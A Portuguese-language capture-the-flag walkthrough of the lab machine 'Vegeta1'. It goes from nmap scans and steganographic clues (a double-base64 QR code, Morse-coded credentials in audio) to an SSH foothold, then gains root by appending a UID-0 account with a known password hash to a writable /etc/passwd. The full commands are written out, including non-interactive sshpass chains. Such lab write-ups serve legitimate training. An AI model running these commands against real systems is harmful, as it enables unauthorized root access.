---
tags: [pentest, ctf, writeup, "OffSec", "apache"]
alvo: "192.168.159.73"
hostname: "Vegeta"
plataforma: "OffSec (Proving Grounds Play)"
servico: "apache-http (static site + stego)"
cve: ""
nivel: "Easy"
status: "rooted"
data: "2026-08-20"
atacante_ip: "192.168.45.183"
---

# Walkthrough — Vegeta1 (192.168.159.73)

> **📁 Artefatos:** ver pasta [`Artefatos/`](Artefatos/) — `qr_find_me.png` (QR extraído do comentário base64 duplo), `hahahaha.wav` (áudio Morse com as credenciais), `imgveg.jpg` (imagem analisada para stego — via morta).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Alternativa visual com Burp Suite](#alternativa-visual-com-burp-suite)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → 22 (SSH) + 80 (Apache 2.4.38)
  → Enum web → robots.txt revela /find_me → QR em base64 duplo → senha "topshellv" (isca)
    → dir bruteforce (wordlist lowercase) → /bulma/hahahaha.wav → Morse → trunks:u$3r
      → SSH como trunks → /etc/passwd gravável (dica no .bash_history)
        → adiciona usuário UID 0 "Tom" → su Tom → root
```

**Resumo executivo:** máquina de stego/OSINT web. O foothold vem de uma cadeia de esteganografia (QR embutido em comentário HTML base64-duplo → isca; e áudio em código Morse com as credenciais reais). O privesc é trivial e clássico: o arquivo `/etc/passwd` é gravável pelo usuário, permitindo adicionar uma conta com UID 0. A própria `.bash_history` do usuário entrega o comando exato.

---

## Como pensar neste alvo

- **Observação inicial:** só 22 e 80 abertas; a home page é uma imagem estática do King Vegeta sem `<title>`. Superfície mínima → tudo está escondido.
- **Restrição:** nenhum CMS, nenhuma versão de aplicação para atacar por CVE. `login.php` e `admin/admin.php` são arquivos vazios (iscas).
- **Pergunta ofensiva:** "onde o autor escondeu a próxima pista?" — típico de máquina de stego: `robots.txt`, comentários HTML, imagens, diretórios com nome temático.
- **Hipótese:** o QR/base64 daria acesso; na prática `topshellv` é isca. A pista real está num diretório com nome de personagem (`/bulma/`) que só aparece com wordlist de palavras comuns/minúsculas.
- **Teste → resultado:** `raft-*` não continha "bulma"; a `directory-list-lowercase-2.3-medium` continha → achou `hahahaha.wav` → Morse → credenciais válidas por SSH.

---

## Conceitos para iniciante total

### Esteganografia em comentário HTML (base64 aninhado)

- **O que é:** esconder dados dentro de um arquivo aparentemente inócuo. Aqui, um comentário `<!-- ... -->` no HTML continha uma string base64 que, decodificada, dava OUTRA string base64, que só então virava um PNG (um QR code).
- **Por que "o bug" existe:** não é um bug de software — é ofuscação. Base64 transforma bytes binários em texto ASCII seguro para colar em HTML; aplicar duas vezes é só para dificultar a leitura casual.
- **Efeito prático:** quem inspeciona o fonte (Ctrl+U) e reconhece `iVBORw0KGgo` (assinatura PNG em base64) recupera a imagem escondida.
- **Analogia:** um bilhete dentro de um envelope, dentro de outro envelope — cada camada é um `base64 -d`.

### Código Morse em áudio (.wav)

- **O que é:** uma mensagem codificada como tons curtos (ponto) e longos (traço) num arquivo de som.
- **Por que existe:** forma clássica de esconder texto onde ninguém "lê" — só ouvindo/decodificando.
- **Efeito prático:** decodificar o Morse revela texto puro — aqui, usuário e senha de SSH.
- **Analogia:** as batidas do sinal de rádio de um navio — pausas e durações formam letras.

### `/etc/passwd` gravável → conta root nova

- **O que é:** `/etc/passwd` lista as contas do sistema. O campo 3 é o **UID**; UID 0 = root.
- **Por que o bug existe:** permissão incorreta — o arquivo ficou gravável por um usuário sem privilégio. Historicamente `passwd` pode conter o hash da senha no 2º campo (formato DES `crypt`), lido quando `/etc/shadow` não tem a entrada.
- **Efeito prático:** basta acrescentar uma linha com UID 0 e um hash de senha conhecido para criar um "root" alternativo.
- **Analogia:** poder reescrever a lista de quem tem a chave-mestra do prédio.

---

## Pré-requisitos

| Item | Valor / Comando de verificação |
|---|---|
| IP do alvo | `192.168.159.73` |
| IP do atacante (tun0) | `ip addr show tun0 \| grep "inet "` → `192.168.45.183` |
| Hostname (se houver) | `Vegeta` (interno; sem vhost, acesso por IP) |
| Ferramentas usadas | `nmap, curl, whatweb, feroxbuster, base64, python3(cv2), decodificador Morse, sshpass/ssh` |
| Wordlists | `raft-medium-*` (falhou p/ bulma), `directory-list-lowercase-2.3-medium.txt` (achou bulma) |

> ⚠️ Variáveis (`<IP_ALVO>`, `<IP_TUN0>`) só aparecem AQUI. No corpo, os valores reais.

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** descobrir a superfície de ataque — quais portas respondem.

**O que fazer:**

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.159.73
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre todas as 65535 portas | Não perder serviço em porta alta |
| `--open` | Mostra só portas abertas | Reduz ruído da saída |
| `-T5` | Timing mais agressivo | Lab controlado, prioriza velocidade |
| `--min-rate=5000` | ≥5000 pacotes/s | Acelera o scan |
| `-Pn` | Pula descoberta por ping | Host pode bloquear ICMP |
| `-n` | Não resolve DNS | Evita atraso de resolução |

**Saída obtida:**

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 14.84 seconds
```

**O que observar:** só SSH (22) e HTTP (80). Sem SMB/DB → o vetor será web.

**Decisão tomada:** seguir para etapa 2 nas portas 22 e 80.

### Etapa 2 — Versões e scripts nas portas encontradas

**O que fazer:**

```bash
nmap -p22,80 -sC -sV -oN /tmp/nmap_192.168.159.73.txt 192.168.159.73
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-p22,80` | Alvo só nas portas achadas | Foco, não re-scan geral |
| `-sC` | Scripts NSE padrão | Enumeração automática (titles, headers) |
| `-sV` | Detecta versão do serviço | Versão exata → CVE certo |
| `-oN arquivo` | Salva saída normal | Registro para o writeup |

**Saída obtida:**

```
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.38 (Debian)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**O que observar:**
- `http-title` → ausente; home é uma imagem estática, sem CMS.
- Versões (OpenSSH 7.9 / Apache 2.4.38 — Debian 10 "buster") → nada explorável por CVE direto.

**Decisão tomada:** enumerar o conteúdo web manualmente (stego, arquivos ocultos).

---

## Fase 2 — Enumeração Web/Serviço

**Hipótese/Objetivo:** identificar stack e superfície escondida.

**O que fazer:**

```bash
curl -sI http://192.168.159.73 | grep -iE "server|x-powered|location|set-cookie"
whatweb http://192.168.159.73
```

**Saída obtida:**

```
Server: Apache/2.4.38 (Debian)
http://192.168.159.73 [200 OK] Apache[2.4.38], HTML5, HTTPServer[Debian Linux][Apache/2.4.38 (Debian)], IP[192.168.159.73]
```

Confirma: só Apache servindo HTML estático, sem framework.

**Checagem de arquivos sensíveis padrão:**

```bash
for f in robots.txt .env .git/HEAD phpinfo.php admin.php wp-config.php config.php backup.zip; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.159.73/$f)
  [ "$CODE" != "404" ] && echo "$CODE → $f"
done
```

**Saída obtida:**

```
200 → robots.txt
```

**Conteúdo do robots.txt:**

```bash
curl -s http://192.168.159.73/robots.txt
```

```
*
/find_me
```

**`/find_me/` é um directory listing** com `find_me.html`. Dentro dele, um comentário HTML gigante em base64 (assinatura `iVBORw0K...` = PNG após 2 decodes):

```bash
curl -s http://192.168.159.73/find_me/find_me.html | grep -oE '<!-- [A-Za-z0-9+/=]+ -->' \
  | sed 's/<!-- //;s/ -->//' | base64 -d | base64 -d > /tmp/vegeta.png
file /tmp/vegeta.png
```

```
/tmp/vegeta.png: PNG image data, 200 x 200, 8-bit/color RGBA, non-interlaced
```

**Decodificar o QR (sem zbar — usando OpenCV):**

```bash
python3 -c "
import cv2
img = cv2.resize(cv2.imread('/tmp/vegeta.png'),(600,600),interpolation=cv2.INTER_NEAREST)
data,_,_ = cv2.QRCodeDetector().detectAndDecode(img)
print(repr(data))"
```

**Saída obtida:**

```
'Password : topshellv'
```

> ⚠️ `topshellv` é **isca** — não é senha de SSH de nenhum usuário nem passphrase de steghide (testado).

**Decisão: rodar feroxbuster?** Sim — CMS/pistas não fecharam. Primeira passada com `raft-medium` achou só iscas:

```
/login.php   (0 bytes, vazio)
/admin/admin.php  (<?php ?>, vazio)
/img/vegeta.jpg
/image/  (vazio)
```

O diretório-chave `/bulma/` **não estava na raft**. Segunda passada com wordlist de minúsculas:

```bash
feroxbuster -u http://192.168.159.73/ \
  -w /usr/share/wordlists/dirbuster/directory-list-lowercase-2.3-medium.txt \
  -k -d 1 --quiet
```

| Flag | O que faz | Por que aqui |
|---|---|---|
| `-w ...lowercase...` | Wordlist de palavras comuns em minúsculas | Contém nomes temáticos (personagens) como "bulma" |
| `-k` | Ignora erros de TLS | Robustez |
| `-d 1` | Profundidade 1 | Alvo raso, evita ruído |
| `--quiet` | Saída limpa | Só os hits |

**Saída obtida (relevante):**

```
/bulma/   →  contém  hahahaha.wav
```

**Decisão tomada:** baixar e decodificar o `.wav`.

---

## Fase 3 — Exploração / Foothold

### Identificação do vetor

**Hipótese/Objetivo:** o `hahahaha.wav` esconde credenciais.

```bash
curl -s http://192.168.159.73/bulma/hahahaha.wav -o /tmp/hahahaha.wav
```

Ao reproduzir, é nitidamente **código Morse**. Decodificado (Morse Code Audio Decoder online, ou `morse2ascii`/análise de tons):

**Saída obtida (texto do Morse):**

```
user: trunks
password: u$3r
```

### Confirmar o vetor no alvo

> P4 do CLAUDE.md — provar que as credenciais funcionam antes de assumir.

```bash
sshpass -p 'u$3r' ssh -o StrictHostKeyChecking=no trunks@192.168.159.73 'id; hostname'
```

**Saída obtida:**

```
uid=1000(trunks) gid=1000(trunks) groups=1000(trunks),24(cdrom),25(floppy),...,111(bluetooth)
Vegeta
```

**Decisão tomada:** shell como `trunks` obtido via SSH → enumerar para privesc.

---

## Fase 4 — Pós-exploração

Shell já interativo (SSH). Reconhecimento imediato:

```bash
id && whoami && hostname
ls -la ~; cat ~/.bash_history
ls -l /etc/passwd
find / -name "local.txt" 2>/dev/null
```

**Saída obtida (recorte):**

```
uid=1000(trunks) ... Vegeta
-rw-r--r-- 1 trunks trunks 33 ... local.txt
-rw------- 1 trunks trunks .bash_history
-rw-r--r-- 1 trunks root 1486 Jun 28 2020 /etc/passwd      <-- gravável por trunks (dono)
/home/trunks/local.txt
```

**`.bash_history` entrega o privesc de graça:**

```
perl -le 'print crypt("Password@973","addedsalt")'
echo "Tom:ad7t5uIalqMws:0:0:User_like_root:/root:/bin/bash" >> /etc/passwd
su Tom
```

**Flag de usuário:**

```bash
cat /home/trunks/local.txt
```

```
f57660d49cfbc5d6a50d2b49752ccbdc
```

---

## Fase 5 — Escalação de Privilégios

> **Regra de ouro:** `sudo -l` primeiro. Aqui o vetor apareceu antes: `/etc/passwd` é gravável pelo usuário `trunks` (é o dono do arquivo).

**Vetor identificado:** `/etc/passwd` gravável → adicionar conta UID 0 com hash de senha conhecido. O hash `ad7t5uIalqMws` é o DES-crypt de `Password@973` (salt `ad`).

**O que fazer:**

```bash
# 1) adicionar a linha de root alternativo (Tom, UID 0)
echo 'Tom:ad7t5uIalqMws:0:0:User_like_root:/root:/bin/bash' >> /etc/passwd

# 2) virar Tom (senha: Password@973). Sem TTY, usar pty:
python3 -c 'import pty; pty.spawn(["su","Tom"])'
```

Execução non-interactive completa a partir do atacante:

```bash
sshpass -p 'u$3r' ssh -tt trunks@192.168.159.73 "
echo 'Tom:ad7t5uIalqMws:0:0:User_like_root:/root:/bin/bash' >> /etc/passwd
python3 -c 'import pty; pty.spawn([\"su\",\"Tom\"])'" <<'IN'
Password@973
id; cat /root/proof.txt; cat /root/*.txt
exit
IN
```

**Saída obtida:**

```
uid=0(root) gid=0(root) groups=0(root)
fbdcd22c954063fca59056f5b3520fde        <-- proof.txt (flag real)
Your flag is in another file...          <-- root.txt (ISCA)
```

> P9/#9 do CLAUDE.md confirmada: `/root/root.txt` é isca; a flag real está em **`proof.txt`**. Ler o conteúdo, não confiar no nome.

**Flag de root:**

```bash
cat /root/proof.txt
```

```
fbdcd22c954063fca59056f5b3520fde
```

---

## Alternativa visual com Burp Suite

**Não executado nesta máquina** — todo o fluxo foi stego + SSH, sem requisição HTTP interceptável relevante. O único ponto web "dinâmico" (`login.php`) é um arquivo vazio de 0 bytes (isca), sem nada a interceptar.

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `feroxbuster` (raft-medium) não achou `/bulma/` | Wordlist raft não contém o nome temático "bulma" | Rodar `directory-list-lowercase-2.3-medium.txt` (palavras comuns/minúsculas) |
| `zbarimg`/`pyzbar` indisponíveis e sem `sudo` (pede senha) | Ferramenta de QR não instalada | Decodificar o QR com `cv2.QRCodeDetector` (OpenCV já presente) |
| `steghide` falhou com `topshellv` nas imagens | `topshellv` é isca; imagens não têm stego | Abandonar a pista do QR; seguir para `/bulma/` (áudio Morse) |
| `su Tom` sem senha aceitável via pipe | `su` exige TTY | `ssh -tt` + `python3 -c 'pty.spawn(["su","Tom"])'` |
| Flag "errada" em `/root/root.txt` | Arquivo isca | Ler todos os `*.txt`; a real está em `proof.txt` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| Credenciais expostas em stego (Morse/QR) | Segredos "escondidos" em conteúdo público servido pelo Apache | Nunca tratar ofuscação como segurança; não publicar credenciais em ativos web |
| `/etc/passwd` gravável por usuário comum | Permissão incorreta (dono = usuário sem privilégio) | Restaurar `root:root 644` em `/etc/passwd`; auditar arquivos críticos graváveis |
| Senha/hash em `.bash_history` | Comando com credencial gravado em histórico | Limpar histórico; usar `/etc/shadow` e ferramentas que não expõem segredos na linha de comando |

---

## Glossário

- **Esteganografia** — esconder informação dentro de outro arquivo (imagem, áudio, texto).
- **Base64** — codificação que converte binário em texto ASCII; reversível com `base64 -d`.
- **QR code** — código de barras 2D; aqui carregava a senha-isca `topshellv`.
- **Código Morse** — codificação de texto em pontos/traços (curto/longo); no `.wav` trazia `trunks:u$3r`.
- **UID 0** — identificador de usuário 0 = root (privilégio total).
- **crypt/DES hash** — hash de senha legado do Unix (`ad7t5uIalqMws` = `crypt("Password@973","ad")`).
- **PTY/TTY** — terminal (pseudo)terminal; alguns programas (`su`, `sudo`) exigem TTY para ler senha.
- **SUID** — bit que faz um binário executar com as permissões do dono (não usado aqui).
- **CVE** — identificador público de uma falha conhecida.
- **GTFOBins** — catálogo de binários Unix abusáveis (https://gtfobins.github.io).

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Cabeçalhos HTTP + whatweb antes de qualquer ferox
- [x] Arquivos sensíveis (robots.txt) checados → levou ao `/find_me`
- [x] Segunda wordlist quando a primeira falhou (raft → lowercase) para achar `/bulma/`
- [x] Vetor confirmado no alvo (SSH funcionou) antes de assumir credenciais
- [x] `sudo -l` mental / enumeração pós-shell (aqui `/etc/passwd` gravável foi o vetor)
- [x] Flags localizadas por `find`, conteúdo lido (root.txt era isca → proof.txt real)
- [x] Artefatos salvos em `Artefatos/` (QR, wav, imagem)
- [x] Todo IP/porta com comando de origem mostrado

---

## Cadeia de exploração resumida

```
nmap portas (22,80) → nmap versões (OpenSSH 7.9 / Apache 2.4.38)
  → robots.txt → /find_me → QR base64-duplo → "topshellv" (isca)
    → ferox lowercase → /bulma/hahahaha.wav → Morse → trunks:u$3r
      → ssh trunks → /etc/passwd gravável (dica no .bash_history)
        → echo 'Tom:...:0:0:...' >> /etc/passwd → su Tom (Password@973) → root
          → proof.txt (root.txt era isca)
```
